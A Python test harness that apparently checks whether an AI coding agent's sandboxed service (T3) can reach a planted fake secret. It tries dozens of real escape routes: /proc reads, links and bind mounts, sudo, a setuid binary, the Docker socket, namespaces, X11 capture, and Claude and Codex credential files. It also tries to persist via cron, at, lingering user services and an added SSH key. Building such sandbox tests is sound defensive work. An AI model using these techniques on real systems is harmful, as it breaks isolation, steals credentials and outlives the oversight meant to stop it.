"""Every way to the made-up secret, tried for real. A way counts as open only when the secret (or the hidden name) came back
or the change is really there. usage: attack.py config.json out.json   Prints nothing about the secret itself."""
import ctypes, glob, json, os, shutil, socket, stat, subprocess, sys, tempfile, time, urllib.request
c = json.load(open(sys.argv[1]))
S, P, P2, NAME, PERSON, PID = c["secret"], c["project"], c["project2"], c["name"], c["person"], c["pid"]
mine = tempfile.mkdtemp(dir=os.path.expanduser("~") if os.access(os.path.expanduser("~"), os.W_OK) else "/tmp")
doors, results = [], {}


def door(name):
    def add(f):
        doors.append((name, f)); return f
    return add


def rd(path):
    with open(path, "rb") as f:
        return S in f.read(1 << 20).decode("utf-8", "replace")


def sh(cmd, t=20, **env):
    p = subprocess.Popen(cmd, shell=True, stdin=subprocess.DEVNULL, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, env=dict(os.environ, **env), start_new_session=True)
    try:
        return p.communicate(timeout=t)[0].decode("utf-8", "replace")
    except subprocess.TimeoutExpired:
        os.killpg(p.pid, 9); return p.communicate()[0].decode("utf-8", "replace")


def put(path):
    with open(path, "w") as f:
        f.write("attack")
    os.unlink(path); return True


def ask(address):
    s = socket.socket(socket.AF_UNIX); s.settimeout(3); s.connect(address)
    return S in s.recv(4096).decode()


door("read a file")(lambda: rd(P + "/plan.txt"))
door("read a file two folders down")(lambda: rd(P + "/a/b/deep.txt"))
door("list the folder")(lambda: "plan.txt" in os.listdir(P))
door("search the folder (grep -r)")(lambda: "plan.txt" in sh("grep -rl %s %s" % (S, P)))
door("learn that it exists (stat)")(lambda: bool(os.stat(P + "/plan.txt")))
door("learn its name from the folder above")(lambda: NAME in os.listdir(os.path.dirname(P)))
door("write a new file")(lambda: put(P + "/new.txt"))
door("change a file")(lambda: open(P + "/change.txt", "a").write("x") == 1)
door("change the rights (chmod)")(lambda: os.chmod(P + "/change.txt", 0o666) is None)
door("project in an open folder (/srv): read")(lambda: rd(P2 + "/plan.txt"))


@door("rename it and put a false one in its place")
def _():
    os.rename(P2, P2 + "-away"); os.mkdir(P2); os.rmdir(P2); os.rename(P2 + "-away", P2); return True


@door("rename the folder above")
def _():
    up = os.path.dirname(P2); os.rename(up, up + "-away"); os.rename(up + "-away", up); return True


@door("symbolic link")
def _():
    os.symlink(P, mine + "/s"); return rd(mine + "/s/plan.txt")


@door("new hard link")
def _():
    os.link(P + "/plan.txt", mine + "/h"); return rd(mine + "/h")


door("old hard link outside")(lambda: rd("/srv/open/old-link.txt"))
door("old hard link outside: write")(lambda: open("/srv/open/old-link-w.txt", "a").write("x") == 1)
door("whole folder also mounted elsewhere (bind)")(lambda: rd("/srv/bind-all/plan.txt"))
door("part of the folder also mounted elsewhere (bind)")(lambda: rd("/srv/bind-part/deep.txt"))
door("file moved in with open rights")(lambda: rd(P2 + "/moved.txt"))
door("folder moved in with open rights")(lambda: rd(P2 + "/moved/in.txt"))
door("moved-in file whose second name the agent kept in an open folder")(lambda: rd("/srv/open/kept.txt"))
door("moved-in file whose second name the agent kept in its own home")(lambda: rd(c["free"] + "/kept.txt"))
door("old snapshot of the drive (btrfs)")(lambda: rd("/srv/btrfs/snap/secret/plan.txt"))
door("drive without rights (vfat)")(lambda: rd("/srv/vfat/secret/plan.txt"))
door("drive without rights (exfat)")(lambda: rd("/srv/exfat/secret/plan.txt"))
door("/proc: the folder a program works in")(lambda: rd("/proc/%d/cwd/plan.txt" % PID))
door("/proc: a file a program has open")(lambda: any(rd(p) for p in glob.glob("/proc/%d/fd/*" % PID) if os.path.isfile(p)) or bool(os.listdir("/proc/%d/fd" % PID)))
door("/proc: root of a program")(lambda: rd("/proc/%d/root%s/plan.txt" % (PID, P)))
door("/proc: environment of a program")(lambda: rd("/proc/%d/environ" % PID))
door("/proc: memory of a program")(lambda: bool(open("/proc/%d/mem" % PID, "rb")))


@door("/proc: name in the command line")
def _():
    return any(NAME in open(p, "rb").read().decode("utf-8", "replace") for p in glob.glob("/proc/[0-9]*/cmdline") if p.split("/")[2] not in (str(os.getpid()), str(os.getppid())) and os.path.exists(p))


door("name in the list of sockets (/proc/net/unix)")(lambda: NAME in open("/proc/net/unix").read())
door("name in the list of mounts")(lambda: NAME in open("/proc/self/mountinfo").read())
door("name in T3's public note or the unit files")(lambda: any(NAME in open(p).read() for p in glob.glob("/etc/t3code/*.json") + glob.glob("/etc/systemd/system/*") if os.path.isfile(p)))
door("T3's record of the folders")(lambda: NAME in open("/etc/t3code/protected/record.json").read())
door("sign-in of Claude")(lambda: rd(c["home"] + "/.claude/.credentials.json"))
door("sign-in of Codex")(lambda: rd(c["home"] + "/.codex/auth.json"))
door("T3 database")(lambda: rd(c["home"] + "/.t3/userdata/statev2.sqlite"))
door("a file in /tmp")(lambda: rd("/tmp/%s-build.log" % NAME))
door("a file in /var/tmp")(lambda: rd("/var/tmp/%s-build.log" % NAME))
door("a file in /dev/shm")(lambda: rd("/dev/shm/%s-cache" % NAME))


@door("shared memory (System V)")
def _():
    libc = ctypes.CDLL(None); libc.shmat.restype = ctypes.c_void_p
    at = libc.shmat(libc.shmget(0x7333, 0, 0), None, 0o10000)
    return at not in (None, ctypes.c_void_p(-1).value) and ctypes.string_at(at, len(S)).decode() == S


door("picture of the screen (X11), with its key")(lambda: len(subprocess.run(["xwd", "-silent", "-root", "-display", ":99"], stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, timeout=10, env=dict(os.environ, XAUTHORITY=c["home"] + "/.Xauthority")).stdout) > 1000)
door("clipboard (X11), with its key")(lambda: S in sh("xclip -o -selection clipboard -display :99", XAUTHORITY=c["home"] + "/.Xauthority"))


door("Wayland screen of the person")(lambda: socket.socket(socket.AF_UNIX).connect("/run/user/%d/wayland-lab" % c["uid"]) is None)


@door("session bus of the person")
def _():
    s = socket.socket(socket.AF_UNIX); s.connect("/run/user/%d/bus" % c["uid"]); s.settimeout(3)
    s.sendall(b"\0AUTH EXTERNAL " + str(os.getuid()).encode().hex().encode() + b"\r\n"); return s.recv(64).startswith(b"OK")


door("sudo with a rule for everybody")(lambda: S in sh("sudo -n /usr/bin/head -5 %s/plan.txt" % P))
door("a setuid copy of 'cat' that the person owns")(lambda: S in sh("/srv/open/setuid-cat %s/plan.txt" % P))
door("Docker socket open to everybody")(lambda: S in sh("docker -H unix:///run/docker.sock run --rm -v %s:/x lab cat /x/plan.txt" % P, 60))
door("raw disk")(lambda: any(os.access(d, os.R_OK) for d in glob.glob("/dev/sd*") + glob.glob("/dev/vd*") + glob.glob("/dev/nvme*n*") + glob.glob("/dev/loop[0-9]*")))
door("own namespaces (unshare), then read")(lambda: S in sh("unshare -Urm sh -c 'cat %s/plan.txt; umount -l /home; umount -lR /; cat %s/plan.txt'" % (P, P)))
door("enter the namespaces of process 1")(lambda: S in sh("nsenter -t 1 -a cat %s/plan.txt" % P))
door("start a job as the person (systemd-run --uid)")(lambda: "Running as unit" in sh("systemd-run --no-ask-password --uid=%s true" % PERSON, 10))
door("change the unit (systemctl edit, set-property)")(lambda: "Warning" not in sh("systemctl --no-ask-password set-property --runtime t3code-free.service TasksMax=99 || echo Warning", 10))
door("web page of the person on this computer")(lambda: S in urllib.request.urlopen("http://127.0.0.1:18080/plan.txt", timeout=5).read().decode())
door("nameless socket of the person (abstract)")(lambda: ask("\0lab-person"))
door("socket file of the person in the project")(lambda: ask(P + "/agent.sock"))


# ---- ways to keep running, or to get out of the unit into a plain session of the same account ----
def outlives(tag):
    return "sh -c 'sleep 7; id > %s/late-%s; sleep 3000'" % (c["late"], tag)


@door("outlives a stop: detached program")
def _():
    subprocess.Popen(["setsid", "nohup", "sh", "-c", outlives("detached") + " & "], stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL); return None


@door("outlives a stop: cron")
def _():
    out = sh("echo '* * * * * sleep 3001' | crontab - && crontab -l"); return "3001" in out


door("outlives a stop: at")(lambda: "job" in sh("echo 'sleep 3002' | at now + 1 minute") and "3002" in sh("at -c $(atq | cut -f1 | head -1)"))


@door("outlives a stop: linger and a user service")
def _():
    sh("loginctl --no-ask-password enable-linger", 10); time.sleep(2)
    run = "/run/user/%d" % os.getuid()
    return "Running as unit" in sh("systemd-run --user --no-ask-password sleep 3003", 10, XDG_RUNTIME_DIR=run, DBUS_SESSION_BUS_ADDRESS="unix:path=" + run + "/bus")


@door("sign in again over ssh with an own key")
def _():
    d = os.path.expanduser("~/.ssh"); os.makedirs(d, 0o700, exist_ok=True)
    if not os.path.exists(d + "/lab"):
        sh("ssh-keygen -q -t ed25519 -N '' -f %s/lab && cat %s/lab.pub >> %s/authorized_keys" % (d, d, d))
    os.chmod(d + "/authorized_keys", 0o600)
    return "uid=%d" % os.getuid() in sh("ssh -i %s/lab -o BatchMode=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null $(id -un)@127.0.0.1 id" % d)


for name, go in doors:
    try:
        r = go(); results[name] = ["open" if r else ("-" if r is None else "closed"), ""]
    except BaseException as e:
        results[name] = ["closed", "%s %s" % (type(e).__name__, str(e).replace(NAME, "NAME").replace(S, "SECRET")[:70])]
results["_"] = [str(os.getuid()), ",".join(map(str, os.getgroups()))]
shutil.rmtree(mine, ignore_errors=True)
tmp = sys.argv[2] + ".tmp"
with open(tmp, "w") as f:
    json.dump(results, f)
os.rename(tmp, sys.argv[2])
